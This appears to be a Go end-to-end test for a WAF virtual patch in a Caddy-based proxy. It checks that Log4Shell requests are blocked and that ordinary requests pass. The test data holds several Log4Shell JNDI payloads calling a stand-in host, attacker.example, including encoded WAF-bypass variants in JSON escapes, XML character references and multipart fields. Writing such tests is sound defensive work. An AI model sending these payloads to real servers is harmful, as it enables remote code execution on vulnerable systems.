//go:build waf_real_caddy

// A virtual patch against the Caddy release asset (#4112): the patch handler
// loads, blocks the exploit whatever the tenant policy, passes a normal
// request, and is gone once it expires. Run by
// .github/workflows/waf-caddy-e2e.yml with WAF_CADDY_BIN.

package app

import (
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/footprintai/containarium/internal/caddytest"
)

func TestWAFRealCaddy_VirtualPatch(t *testing.T) {
	const patched, neighbour = "patched.waf.test", "neighbour.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", patched, neighbour)
	ip, port, hits := caddytest.Backend(t)

	src := &patchedWAF{staticWAF: staticWAF{def: RouteWAF{Tenant: "acme"}}, block: true,
		patches: map[string][]IngressPatch{patched: {log4shellPatch("p1", patchEpoch.Add(time.Hour))}}}
	p := NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	p.SetIngressWAFSource(src)
	now := patchEpoch
	withClock(p, &now)
	job := NewRouteSyncJob(nil, p, 0)
	routes := []*RouteRecord{dbRoute(patched, ip, port, RouteProtocolHTTP), dbRoute(neighbour, ip, port, RouteProtocolHTTP)}
	sync := func(step string) {
		t.Helper()
		if err := job.syncHTTPRoutes(routes); err != nil {
			t.Fatalf("%s: sync: %v", step, err)
		}
		if o, ok := patchOutcomeFor(t, p, patched); ok && !o.Applied {
			t.Fatalf("%s: patch not applied: %s", step, o.Reason)
		}
	}
	jsonExploit := caddytest.Request(patched, "POST", "application/json", `{"name":"${jndi:ldap://attacker.example/a}"}`)
	// Encoded forms the application decodes before Log4j sees the string;
	// each got through before the rule decoded them (#4118 review).
	bs := string(rune(0x5c))
	multipart := strings.ReplaceAll("--XX\nContent-Disposition: form-data; name=\"f\"; filename=\"FILENAME\"\nContent-Type: text/plain\n\nCONTENT\n--XX--\n", "\n", "\r\n")
	encoded := []struct{ name, contentType, body string }{
		{"JSON-escaped dollar", "application/json", `{"name":"` + bs + `u0024{jndi:ldap://attacker.example/a}"}`},
		{"JSON-escaped letter", "application/json", `{"name":"${` + bs + `u006andi:ldap://attacker.example/a}"}`},
		{"XML character reference", "application/xml", `<a>&#36;{jndi:ldap://attacker.example/a}</a>`},
		{"multipart file name", "multipart/form-data; boundary=XX",
			strings.NewReplacer("FILENAME", "${jndi:ldap://attacker.example/a}", "CONTENT", "hello").Replace(multipart)},
		{"multipart file content", "multipart/form-data; boundary=XX",
			strings.NewReplacer("FILENAME", "a.txt", "CONTENT", "${jndi:ldap://attacker.example/a}").Replace(multipart)},
	}

	for _, tenant := range []struct {
		name string
		rw   RouteWAF
	}{
		{"tenant OFF", RouteWAF{Tenant: "acme"}},
		{"tenant DETECT", optedIn("acme", IngressWAFPolicy{})},
	} {
		src.def = tenant.rw
		sync(tenant.name)
		c.Expect(t, hits, tenant.name+", Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusForbidden, false)
		c.Expect(t, hits, tenant.name+", Log4Shell in a JSON body", patched, jsonExploit, http.StatusForbidden, false)
		for _, e := range encoded {
			c.Expect(t, hits, tenant.name+", Log4Shell as "+e.name, patched,
				caddytest.Request(patched, "POST", e.contentType, e.body), http.StatusForbidden, false)
		}
		c.Expect(t, hits, tenant.name+", JSON body with an ordinary escape", patched,
			caddytest.Request(patched, "POST", "application/json", `{"price":"`+bs+`u00245"}`), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", Log4Shell to an unpatched host", neighbour, caddytest.Log4Shell(t, neighbour), http.StatusOK, true)
	}

	// Expired: nothing removed it from the source, and the exploit's bytes
	// reach the server again.
	src.def = RouteWAF{Tenant: "acme"}
	now = patchEpoch.Add(time.Hour)
	sync("expired")
	if _, ok := patchOutcomeFor(t, p, patched); ok {
		t.Error("an expired patch is reported")
	}
	c.Expect(t, hits, "expired, Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusOK, true)
	c.Expect(t, hits, "expired, plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
}
